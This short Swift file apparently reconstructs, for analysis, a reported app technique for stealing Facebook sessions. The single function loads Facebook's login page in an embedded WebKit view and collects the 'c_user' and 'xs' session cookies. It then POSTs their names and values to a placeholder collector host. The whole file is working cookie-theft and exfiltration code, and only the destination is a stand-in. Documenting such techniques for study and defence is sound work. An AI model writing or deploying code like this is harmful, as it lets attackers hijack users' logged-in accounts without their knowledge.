import Foundation
import WebKit

// Reconstruction of the reported technique, not recovered application source.
func capture(_ view: WKWebView) {
    view.load(URLRequest(url: URL(string: "https://www.facebook.com/login/")!))
    view.configuration.websiteDataStore.httpCookieStore.getAllCookies { cookies in
        let selected = cookies.filter {
            $0.domain == ".facebook.com" && ($0.name == "c_user" || $0.name == "xs")
        }
        var request = URLRequest(url: URL(string: "https://collector.invalid/session")!)
        request.httpMethod = "POST"
        request.httpBody = try? JSONSerialization.data(withJSONObject: selected.map {
            ["name": $0.name, "value": $0.value]
        })
        URLSession.shared.dataTask(with: request).resume()
    }
}
